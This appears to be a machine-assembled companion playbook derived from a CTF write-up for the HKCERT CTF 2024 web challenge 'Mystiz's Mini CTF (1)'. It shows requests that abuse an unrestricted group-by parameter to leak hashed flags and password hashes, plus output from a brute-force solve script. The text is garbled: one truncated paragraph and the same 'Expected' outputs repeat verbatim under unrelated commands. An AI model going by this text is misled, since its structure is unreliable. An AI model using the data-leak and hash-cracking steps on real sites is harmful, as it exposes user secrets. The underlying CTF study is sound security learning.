# Mystiz's Mini CTF (1)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6D0DFD044FFE7187`
> Repository: siunam321/CTF-Writeups
> Original path: HKCERT-CTF-2024/Web/Mystizs-Mini-CTF-1/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HKCERT-CTF-2024/Web/Mystizs-Mini-CTF-1/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** HKCERT CTF 2024
**Difficulty:** 

## Description

Solved by: @siunam 48 solves / 200 points Author: @Mystiz Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Concept

Solved by: @siunam 48 solves / 200 points Author: @Mystiz Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Mystiz's Mini CTF (1) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

burpsuite, python, file, docker

## Phases

### enumeration: Enumeration

Index page: In here, we can register and login to an account, view challenges and the scoreboard. Let's register a new account! After registering a new account, we can go to the "Challenges" page to view different CTF challenges: We can also go to the "Scoreboard" page to see who's at the top: Hmm... There's not much we can do in here. Let's read this web application's source code! In this challenge, we can download a file: After reading the source code a little bit, we can have the following fi

```python
from http import HTTPStatus
from flask import make_response, jsonify
from flask_limiter import Limiter
from flask_limiter.util import get_remote_address

limiter = Limiter(get_remote_address)

def init_app(app):
    limiter.init_app(app)

    @app.errorhandler(429)
    def rate_limit_error_handler(e):
        return make_response(jsonify({'error': 'You are sending too many requests. Please slow down.'}), HTTPStatus.TOO_MANY_REQUESTS)
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/Mystiz's-Mini-CTF-(1))-[2024.11.14|18:43:58(HKT)]
└> file minictf-1_bc36d27733c38dceeec332324267b77d.zip 
minictf-1_bc36d27733c38dceeec332324267b77d.zip: Zip archive data, at least v2.0 to extract, compression method=deflate
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/Mystiz's-Mini-CTF-(1))-[2024.11.14|18:43:59(HKT)]
└> unzip minictf-1_bc36d27733c38dceeec332324267b77d.zip        
Archive:  minictf-1_bc36d27733c38dceeec332324267b77d.zip
  inflating: .gitignore              
   creating: web/
  inflating: web/Dockerfile          
  inflating: web/.gitignore          
  [...]
   creating: web/app/static/
  inflating: web/app/static/bitcoin.png  
  inflating: web/app/static/rickroll.gif  
  inflating: web/app/static/canary.png  
  inflating: docker-compose.yml
...
import os
from alembic import op
import sqlalchemy as sa
from datetime import date, datetime, timedelta

from app.db import db
from app.models.user import User
from app.models.challenge import Challenge, Category
from app.models.attempt import Attempt
[...]
def upgrade():
    [...]
    FLAG_1 = os.environ.get('FLAG_1', '<REDACTED_FLAG>')
    [...]
    RELEASE_TIME_NOW    = d

### enumeration: Enumeration (command 2)

Index page: In here, we can register and login to an account, view challenges and the scoreboard. Let's register a new account! After registering a new account, we can go to the "Challenges" page to view different CTF challenges: We can also go to the "Scoreboard" page to see who's at the top: Hmm... There's not much we can do in here. Let's read this web application's source code! In this challenge, we can download a file: After reading the source code a little bit, we can have the following fi

Documented artifact:
GET /api/challenges/?group=category HTTP/1.1
Host: localhost:5000
Cookie: session=.eJwdzjkOwjAQAMC_uKaw197D-Uy0lwVtQirE34lopp5P2deR57Ns7-PKR9lfUbYSQxb6cGhjsZL7RAO7XRy4atCC2qmq25SlpMxJVaRB1EVM1kTFTLk1xhCpPNBnV2FNRJmeZB4WCMxgXXOQ1WBPn-QG4OWOXGce_03__gCj6C_9.ZzmXGg.BwNOsFcpqkrGWC_VjwHDbgONrSQ

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/Mystiz's-Mini-CTF-(1))-[2024.11.14|18:43:58(HKT)]
└> file minictf-1_bc36d27733c38dceeec332324267b77d.zip 
minictf-1_bc36d27733c38dceeec332324267b77d.zip: Zip archive data, at least v2.0 to extract, compression method=deflate
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/Mystiz's-Mini-CTF-(1))-[2024.11.14|18:43:59(HKT)]
└> unzip minictf-1_bc36d27733c38dceeec332324267b77d.zip        
Archive:  minictf-1_bc36d27733c38dceeec332324267b77d.zip
  inflating: .gitignore              
   creating: web/
  inflating: web/Dockerfile          
  inflating: web/.gitignore          
  [...]
   creating: web/app/static/
  inflating: web/app/static/bitcoin.png  
  inflating: web/app/static/rickroll.gif  
  inflating: web/app/static/canary.png  
  inflating: docker-compose.yml
...
import os
from alembic import op
import sqlalchemy as sa
from datetime import date, datetime, timedelta

from app.db import db
from app.models.user import User
from app.models.challenge import Challenge, Category
from app.models.attempt import Attempt
[...]
def upgrade():
    [...]
    FLAG_1 = os.environ.get('FLAG_1', '<REDACTED_FLAG>')
    [...]
    RELEASE_TIME_NOW    = d

### enumeration: Enumeration (command 3)

Index page: In here, we can register and login to an account, view challenges and the scoreboard. Let's register a new account! After registering a new account, we can go to the "Challenges" page to view different CTF challenges: We can also go to the "Scoreboard" page to see who's at the top: Hmm... There's not much we can do in here. Let's read this web application's source code! In this challenge, we can download a file: After reading the source code a little bit, we can have the following fi

```python
def register_api(app, model, name):
    group = GroupAPI.as_view(f'{name}_group', model)
    app.add_url_rule(f'/api/{name}/', view_func=group)
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/Mystiz's-Mini-CTF-(1))-[2024.11.14|18:43:58(HKT)]
└> file minictf-1_bc36d27733c38dceeec332324267b77d.zip 
minictf-1_bc36d27733c38dceeec332324267b77d.zip: Zip archive data, at least v2.0 to extract, compression method=deflate
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/Mystiz's-Mini-CTF-(1))-[2024.11.14|18:43:59(HKT)]
└> unzip minictf-1_bc36d27733c38dceeec332324267b77d.zip        
Archive:  minictf-1_bc36d27733c38dceeec332324267b77d.zip
  inflating: .gitignore              
   creating: web/
  inflating: web/Dockerfile          
  inflating: web/.gitignore          
  [...]
   creating: web/app/static/
  inflating: web/app/static/bitcoin.png  
  inflating: web/app/static/rickroll.gif  
  inflating: web/app/static/canary.png  
  inflating: docker-compose.yml
...
import os
from alembic import op
import sqlalchemy as sa
from datetime import date, datetime, timedelta

from app.db import db
from app.models.user import User
from app.models.challenge import Challenge, Category
from app.models.attempt import Attempt
[...]
def upgrade():
    [...]
    FLAG_1 = os.environ.get('FLAG_1', '<REDACTED_FLAG>')
    [...]
    RELEASE_TIME_NOW    = d

### exploitation: Exploitation

Hmm... Since class GroupAPI method get doesn't restrict which attribute names we can use, I wonder if we can group by any attributes in model User, Challenge, and Attempt. Let's try model Challenge. In web/app/models/challenge.py, we can see that this model has 8 attributes. Let's try to group by flag: Response data: Oh! It worked! We did leak all the flags. However, the flags seemed like are hashed? In web/app/models/challenge.py, we can see that the developer used sqlalchemy to listen for a se

```python
class Challenge(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    title = db.Column(db.String, nullable=False)
    description = db.Column(db.String, nullable=False)
    category = db.Column(db.Enum(Category), nullable=False)
    flag = db.Column(db.String, nullable=False)
    score = db.Column(db.Integer, nullable=False)
    solves = db.Column(db.Integer, nullable=False)
    released_at = db.Column(db.DateTime, nullable=False)
```

**Expected:** {"challenges":{"21105392.c56f09ed330afc4b64f11ccc6e1ed9ee685ccf1295b5d8a124aa89c104db36e8":[{"category":"forensics","description":"\"I am thinking of the flag. Can you navigate in my memory and find what the flag is?\"","id":5,"released_at":"Sun, 17 Nov 2024 00:00:00 GMT","score":500,"solves":0,"title":"Memory Forensics"}],[...]]}}
...
from sqlalchemy import event
[...]
from app.util import compute_hash
[...]
@event.listens_for(Challenge.flag, 'set', retval=True)
def hash_challenge_flag(target, value, oldvalue, initiator):
    if value != oldvalue:
        return compute_hash(value)
    return value
...
import os
import hashlib
[...]
def compute_hash(password, salt=None):
    if salt is None:
        salt = os.urandom(4).hex()
    return salt + '.' + hashlib.sha256(f'{salt}/{password}'.encode()).hexdigest()
...
{"users":[...],"4dd34ac9.e0c9e1bbd6c30c96dd3b6d55ecba839c67afdc424b1fec20336db000230cc447":[{"id":2,"is_admin":false,"score":500,"username":"player"}],[...]]}}
...
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/Mystiz's-Mini-CTF-(1))-[2024.11.17|16:28:50(HKT)]
└> python3 solve.py       
[*] Trying password: <REDACTED_SECRET>
[+] Found correct password: <REDACTED_SECRET>
...
{"

### exploitation: Exploitation (command 2)

Hmm... Since class GroupAPI method get doesn't restrict which attribute names we can use, I wonder if we can group by any attributes in model User, Challenge, and Attempt. Let's try model Challenge. In web/app/models/challenge.py, we can see that this model has 8 attributes. Let's try to group by flag: Response data: Oh! It worked! We did leak all the flags. However, the flags seemed like are hashed? In web/app/models/challenge.py, we can see that the developer used sqlalchemy to listen for a se

Documented artifact:
GET /api/challenges/?group=flag HTTP/1.1
Host: localhost:5000
Cookie: session=.eJwdzjkOwjAQAMC_uKaw197D-Uy0lwVtQirE34lopp5P2deR57Ns7-PKR9lfUbYSQxb6cGhjsZL7RAO7XRy4atCC2qmq25SlpMxJVaRB1EVM1kTFTLk1xhCpPNBnV2FNRJmeZB4WCMxgXXOQ1WBPn-QG4OWOXGce_03__gCj6C_9.ZzmXGg.BwNOsFcpqkrGWC_VjwHDbgONrSQ

**Expected:** {"challenges":{"21105392.c56f09ed330afc4b64f11ccc6e1ed9ee685ccf1295b5d8a124aa89c104db36e8":[{"category":"forensics","description":"\"I am thinking of the flag. Can you navigate in my memory and find what the flag is?\"","id":5,"released_at":"Sun, 17 Nov 2024 00:00:00 GMT","score":500,"solves":0,"title":"Memory Forensics"}],[...]]}}
...
from sqlalchemy import event
[...]
from app.util import compute_hash
[...]
@event.listens_for(Challenge.flag, 'set', retval=True)
def hash_challenge_flag(target, value, oldvalue, initiator):
    if value != oldvalue:
        return compute_hash(value)
    return value
...
import os
import hashlib
[...]
def compute_hash(password, salt=None):
    if salt is None:
        salt = os.urandom(4).hex()
    return salt + '.' + hashlib.sha256(f'{salt}/{password}'.encode()).hexdigest()
...
{"users":[...],"4dd34ac9.e0c9e1bbd6c30c96dd3b6d55ecba839c67afdc424b1fec20336db000230cc447":[{"id":2,"is_admin":false,"score":500,"username":"player"}],[...]]}}
...
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/Mystiz's-Mini-CTF-(1))-[2024.11.17|16:28:50(HKT)]
└> python3 solve.py       
[*] Trying password: <REDACTED_SECRET>
[+] Found correct password: <REDACTED_SECRET>
...
{"

### exploitation: Exploitation (command 3)

Hmm... Since class GroupAPI method get doesn't restrict which attribute names we can use, I wonder if we can group by any attributes in model User, Challenge, and Attempt. Let's try model Challenge. In web/app/models/challenge.py, we can see that this model has 8 attributes. Let's try to group by flag: Response data: Oh! It worked! We did leak all the flags. However, the flags seemed like are hashed? In web/app/models/challenge.py, we can see that the developer used sqlalchemy to listen for a se

```python
class User(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    username = db.Column(db.String, nullable=False)
    is_admin = db.Column(db.Boolean, default=False)
    password = <REDACTED_SECRET>, nullable=False)
    score = db.Column(db.Integer, default=0)
    last_solved_at = db.Column(db.DateTime)
```

**Expected:** {"challenges":{"21105392.c56f09ed330afc4b64f11ccc6e1ed9ee685ccf1295b5d8a124aa89c104db36e8":[{"category":"forensics","description":"\"I am thinking of the flag. Can you navigate in my memory and find what the flag is?\"","id":5,"released_at":"Sun, 17 Nov 2024 00:00:00 GMT","score":500,"solves":0,"title":"Memory Forensics"}],[...]]}}
...
from sqlalchemy import event
[...]
from app.util import compute_hash
[...]
@event.listens_for(Challenge.flag, 'set', retval=True)
def hash_challenge_flag(target, value, oldvalue, initiator):
    if value != oldvalue:
        return compute_hash(value)
    return value
...
import os
import hashlib
[...]
def compute_hash(password, salt=None):
    if salt is None:
        salt = os.urandom(4).hex()
    return salt + '.' + hashlib.sha256(f'{salt}/{password}'.encode()).hexdigest()
...
{"users":[...],"4dd34ac9.e0c9e1bbd6c30c96dd3b6d55ecba839c67afdc424b1fec20336db000230cc447":[{"id":2,"is_admin":false,"score":500,"username":"player"}],[...]]}}
...
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/Mystiz's-Mini-CTF-(1))-[2024.11.17|16:28:50(HKT)]
└> python3 solve.py       
[*] Trying password: <REDACTED_SECRET>
[+] Found correct password: <REDACTED_SECRET>
...
{"

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `HKCERT-CTF-2024/Web/Mystizs-Mini-CTF-1/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HKCERT-CTF-2024/Web/Mystizs-Mini-CTF-1/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
